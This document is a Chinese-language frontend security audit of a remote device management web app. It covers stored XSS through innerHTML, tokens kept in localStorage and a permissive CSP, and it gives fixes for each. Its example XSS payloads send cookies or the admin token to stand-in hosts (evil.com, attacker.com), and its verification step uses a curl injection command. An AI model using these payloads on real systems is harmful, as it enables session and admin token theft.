# 前端与浏览器安全审计报告 v1.0
**项目**: HomeEdge Remote Cloud Server
**审计时间**: 2026-04-12
**审计专家**: Frontend Security Auditor
**审计框架**: OWASP Top 10 + 前端安全标准

---

## 一、前端高危渲染点清单

### 1.1 已识别的前端渲染点

| 位置 | 文件:行号 | 渲染方式 | 风险等级 |
|------|-----------|----------|----------|
| 设备列表 | index.html:451 | innerHTML + 模板字符串 | 🟡 中 |
| 设备详情 | index.html:454-458 | innerHTML + 模板字符串 | 🟡 中 |
| 管理后台设备列表 | admin.html:718 | innerHTML + 模板字符串 | 🟡 中 |
| 用户列表 | admin.html:741 | innerHTML + 模板字符串 | 🟡 中 |
| 分组列表 | admin.html:794 | innerHTML + 模板字符串 | 🟡 中 |
| 统计列表 | admin.html:820 | innerHTML + 模板字符串 | 🟡 中 |
| API Keys 列表 | admin.html:842 | innerHTML + 模板字符串 | 🟡 中 |

### 1.2 不存在的功能 (安全优势)

| 功能 | 状态 |
|------|------|
| 富文本渲染 | ❌ 不存在 |
| Markdown 渲染 | ❌ 不存在 |
| SVG 预览 | ❌ 不存在 |
| PDF 预览 | ❌ 不存在 |
| 文件上传 | ❌ 不存在 |
| 用户生成内容展示 | ❌ 不存在 |

---

## 二、XSS 漏洞分析

### 2.1 存储型 XSS 风险

**严重等级**: 🟡 MEDIUM
**确认状态**: NEEDS VERIFICATION
**位置**: [index.html:451-460](file:///d:/code/homeedge-remote/web-ui/index.html#L451-L460)

#### 漏洞证据
```javascript
// index.html:451-460 - 设备列表渲染
deviceListEl.innerHTML = devices.map(device => `
  <div class="device-item ... onclick="selectDevice('${device.id}', '${device.status}')">
    <div class="device-name">${device.name}</div>
    <div class="device-model">${device.model} • Android ${device.osVersion}</div>
  </div>
`).join('');
```

#### 攻击场景
如果攻击者能够：
1. 创建或修改设备名称为恶意 payload
2. 如 `<img src=x onerror="fetch('https://evil.com/steal?cookie='+document.cookie)">`

#### 影响范围
| 维度 | 评估 |
|------|------|
| 批量利用 | ⚠️ 需要修改设备名称 |
| 全租户影响 | ❌ 仅影响设备所有者 |
| 自动化 | ⚠️ 可自动化修改设备名称 |
| 数据泄露 | ✅ 可窃取 Token |
| 管理员权限失陷 | ⚠️ 管理员查看时可能触发 |

#### 修复建议
```javascript
// 使用 textContent 而不是 innerHTML
const div = document.createElement('div');
div.textContent = device.name;
element.appendChild(div);

// 或者转义 HTML
function escapeHtml(str) {
  const div = document.createElement('div');
  div.textContent = str;
  return div.innerHTML;
}
```

---

### 2.2 管理后台 innerHTML 渲染

**严重等级**: 🟡 MEDIUM
**确认状态**: LIKELY
**位置**: [admin.html:718-842](file:///d:/code/homeedge-remote/web-ui/admin.html#L718-L842)

#### 漏洞证据
```javascript
// admin.html:718 - 设备列表
tbody.innerHTML = devices.devices?.slice(0, 5).map(d => `
    <tr>
        <td>${d.device_id?.substring(0, 12)}...</td>
        <td>${d.name || '未命名'}</td>  // ❌ 直接插入
        <td>${d.model || '-'}</td>
        <td><span class="status-badge status-${d.status}">${d.status}</span></td>
    </tr>
`).join('');

// admin.html:741 - 用户列表
tbody.innerHTML = data.users?.map(u => `
    <tr>
        <td>${u.username}</td>
        <td>${u.email}</td>  // ❌ 直接插入
    </tr>
`).join('');
```

#### 攻击场景
如果数据库中的 name/email 字段包含 XSS payload，当管理员查看管理后台时会触发。

#### 触发条件
1. 普通用户将设备名称修改为 XSS payload
2. 管理员登录管理后台查看设备列表
3. XSS payload 在管理员浏览器执行

#### 影响范围
| 维度 | 评估 |
|------|------|
| 批量利用 | ✅ 可批量创建恶意名称设备 |
| 全租户影响 | ⚠️ 影响查看该列表的管理员 |
| 自动化 | ✅ 可自动化利用 |
| 数据泄露 | ✅ 管理员 Token/Cookie 被窃 |
| 管理员权限失陷 | ✅ 可获取管理员权限 |

#### 修复建议
```javascript
// 转义函数
function escapeHtml(text) {
  const map = {
    '&': '&amp;',
    '<': '&lt;',
    '>': '&gt;',
    '"': '&quot;',
    "'": '&#039;'
  };
  return text.replace(/[&<>"']/g, m => map[m]);
}

// 使用转义
tbody.innerHTML = devices.devices?.slice(0, 5).map(d => `
    <tr>
        <td>${escapeHtml(d.device_id?.substring(0, 12))}...</td>
        <td>${escapeHtml(d.name || '未命名')}</td>
    </tr>
`).join('');
```

---

## 三、敏感信息暴露问题

### 3.1 Token 存储在 localStorage

**严重等级**: 🟡 MEDIUM
**确认状态**: CONFIRMED
**位置**: [admin.html:599-640](file:///d:/code/homeedge-remote/web-ui/admin.html#L599-L640)

#### 漏洞证据
```javascript
// admin.html:599 - 读取 Token
let token = localStorage.getItem('token');

// admin.html:640 - 存储 Token
localStorage.setItem('token', token);

// admin.html:677 - 删除 Token
localStorage.removeItem('token');
```

#### 风险分析

| 风险类型 | 说明 |
|----------|------|
| XSS 攻击 | 如果存在 XSS，攻击者可读取 localStorage 中的 Token |
| 恶意扩展 | 浏览器恶意扩展可读取 localStorage |
| 共享电脑 | 多用户共用电脑时 Token 可能被滥用 |

#### 影响范围
| 维度 | 评估 |
|------|------|
| 批量利用 | ⚠️ 需要 XSS 配合 |
| 全租户影响 | ❌ 仅影响当前用户 |
| 自动化 | ⚠️ 需要 XSS payload |
| 数据泄露 | ✅ Token 可能被盗 |

#### 修复建议
使用 HttpOnly Cookie 存储 Token：
```javascript
// 后端设置 Cookie
res.cookie('token', token, {
  httpOnly: true,
  secure: true,
  sameSite: 'strict'
});

// 前端不再需要手动存储 Token
```

---

### 3.2 API_BASE 硬编码

**严重等级**: 🟢 LOW
**确认状态**: CONFIRMED
**位置**: [admin.html:602](file:///d:/code/homeedge-remote/web-ui/admin.html#L602)

#### 漏洞证据
```javascript
const API_BASE = '/api/admin';
```

#### 风险分析
API 路径暴露在前端代码中，可能被攻击者用于探测内部接口。

#### 修复建议
API 路径可配置化，但不构成直接安全风险。

---

## 四、浏览器侧防护检查

### 4.1 CSP (Content Security Policy)

**严重等级**: 🟡 需要改进
**确认状态**: CONFIRMED
**位置**: [security.js:94-101](file:///d:/code/homeedge-remote/cloud-server/middleware/security.js#L94-L101)

#### 当前 CSP 配置
```javascript
res.setHeader('Content-Security-Policy',
  "default-src 'self'; " +
  "script-src 'self' 'unsafe-inline' 'unsafe-eval'; " +  // ⚠️ 宽松
  "style-src 'self' 'unsafe-inline'; " +
  "img-src 'self' data: https:; " +
  "connect-src 'self' wss: https:; " +
  "frame-ancestors 'none';"
);
```

#### 问题
| 指令 | 当前值 | 风险 |
|------|--------|------|
| script-src | 'unsafe-inline' 'unsafe-eval' | ⚠️ 允许内联脚本，降低 XSS 防护 |
| style-src | 'unsafe-inline' | ⚠️ 允许内联样式 |

#### 修复建议
```javascript
res.setHeader('Content-Security-Policy',
  "default-src 'self'; " +
  "script-src 'self'; " +  // 移除 unsafe-inline/eval
  "style-src 'self'; " +  // 移除 unsafe-inline
  "img-src 'self' data: https:; " +
  "connect-src 'self' wss: https:; " +
  "frame-ancestors 'none';"
);
```

---

### 4.2 X-Frame-Options

**严重等级**: ✅ 已配置
**确认状态**: CONFIRMED
**位置**: [security.js:104](file:///d:/code/homeedge-remote/cloud-server/middleware/security.js#L104)

```javascript
res.setHeader('X-Frame-Options', 'DENY');
```

✅ 可防止 Clickjacking 攻击

---

### 4.3 X-XSS-Protection

**严重等级**: ✅ 已配置
**确认状态**: CONFIRMED
**位置**: [security.js:83](file:///d:/code/homeedge-remote/cloud-server/middleware/security.js#L83)

```javascript
res.setHeader('X-XSS-Protection', '1; mode=block');
```

✅ 已启用 XSS 过滤器

---

### 4.4 postMessage origin 校验

**严重等级**: ✅ 无此功能
**确认状态**: CONFIRMED

项目不使用 postMessage 进行跨域通信，无此风险。

---

## 五、攻击路径分析

### 攻击路径 #1: 存储型 XSS -> 管理员 Token 窃取

```
攻击前提:
- 攻击者是注册用户，可以创建设备

攻击步骤:
1. 将设备名称修改为 XSS payload:
   <img src=x onerror="fetch('https://attacker.com/steal?cookie='+localStorage.getItem('token'))">

2. 当管理员登录管理后台查看设备列表时，XSS payload 执行

3. 管理员的 Token 被发送到攻击者服务器

4. 攻击者使用窃取的 Token 获取管理员权限

影响:
- 管理员权限失陷
- 所有用户数据泄露
```

### 攻击路径 #2: 前端探测内部 API

```
攻击前提:
- 攻击者可以访问前端代码

攻击步骤:
1. 查看 admin.html 中的 API_BASE 定义

2. 尝试访问 /api/admin/* 内部接口

3. 如果后端未正确鉴权，可能访问敏感数据

影响:
- 内部接口信息泄露
```

---

## 六、漏洞优先级总结

### 🟡 P2 - 中危 (2个)

| ID | 漏洞 | 位置 | 批量利用 | 全租户 |
|----|------|------|----------|--------|
| F001 | innerHTML XSS | index.html:451 | ⚠️ | ❌ |
| F002 | innerHTML XSS | admin.html:718-842 | ✅ | ⚠️ |

### 🟢 P3 - 低危 (2个)

| ID | 漏洞 | 位置 | 批量利用 | 全租户 |
|----|------|------|----------|--------|
| F003 | localStorage Token | admin.html:599 | ⚠️ | ❌ |
| F004 | CSP unsafe-inline | security.js:94 | ⚠️ | ❌ |

---

## 七、修复建议

### P2-1: index.html 设备列表 XSS

**优先级**: P2
**文件**: [index.html:451-460](file:///d:/code/homeedge-remote/web-ui/index.html#L451-L460)

```javascript
// 添加转义函数
function escapeHtml(text) {
  if (!text) return '';
  const map = {
    '&': '&amp;',
    '<': '&lt;',
    '>': '&gt;',
    '"': '&quot;',
    "'": '&#039;'
  };
  return String(text).replace(/[&<>"']/g, m => map[m]);
}

// 修改渲染代码
deviceListEl.innerHTML = devices.map(device => `
  <div class="device-item ...">
    <div class="device-name">${escapeHtml(device.name)}</div>
    <div class="device-model">${escapeHtml(device.model)} • Android ${escapeHtml(device.osVersion)}</div>
  </div>
`).join('');
```

### P2-2: admin.html 管理后台 XSS

**优先级**: P2
**文件**: [admin.html:718-842](file:///d:/code/homeedge-remote/web-ui/admin.html#L718-L842)

在 HTML 头部添加全局转义函数：
```html
<script>
function escapeHtml(text) {
  if (!text) return '';
  const map = {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#039;'};
  return String(text).replace(/[&<>"']/g, m => map[m]);
}
</script>
```

然后修改所有 innerHTML 使用转义函数。

### P3-1: 改进 CSP

**优先级**: P3
**文件**: [security.js:94-101](file:///d:/code/homeedge-remote/cloud-server/middleware/security.js#L94-L101)

```javascript
res.setHeader('Content-Security-Policy',
  "default-src 'self'; " +
  "script-src 'self'; " +
  "style-src 'self'; " +
  "img-src 'self' data: https:; " +
  "connect-src 'self' wss: https:; " +
  "frame-ancestors 'none';"
);
```

---

## 八、验证方法

### 8.1 XSS 验证

```bash
# 1. 尝试注入 XSS payload 到设备名称
curl -X PUT http://localhost:3001/api/devices/<device_id> \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name":"<img src=x onerror=alert(1)>"}'

# 2. 登录管理后台查看设备列表
# 如果弹窗显示 1，说明存在 XSS
```

### 8.2 Token 存储验证

```javascript
// 在浏览器控制台执行
localStorage.getItem('token');
// 如果返回 Token，说明存储在 localStorage 中
```

---

## 九、总体评估

### 9.1 前端安全总结

| 类别 | 评估 | 说明 |
|------|------|------|
| XSS 风险 | 🟡 存在中危 | innerHTML 直接渲染 |
| Token 安全 | 🟡 存在中危 | localStorage 存储 |
| CSP 配置 | 🟡 需改进 | unsafe-inline/eval |
| Clickjacking | ✅ 已防护 | X-Frame-Options DENY |
| postMessage | ✅ 无风险 | 不使用该功能 |

### 9.2 安全评分

| 类别 | 评分 |
|------|------|
| XSS 防护 | 70/100 |
| Token 安全 | 75/100 |
| CSP 配置 | 75/100 |
| 浏览器防护 | 85/100 |
| **综合评分** | **76/100 C** |

### 9.3 建议优先级

| 优先级 | 修复项 | 工作量 |
|--------|--------|--------|
| P2 | admin.html innerHTML XSS | 中 |
| P2 | index.html innerHTML XSS | 小 |
| P3 | 改进 CSP | 小 |
| P3 | Token 改用 HttpOnly Cookie | 大 |

---

**报告生成**: Frontend Security Auditor
**审计时间**: 2026-04-12
**报告版本**: v1.0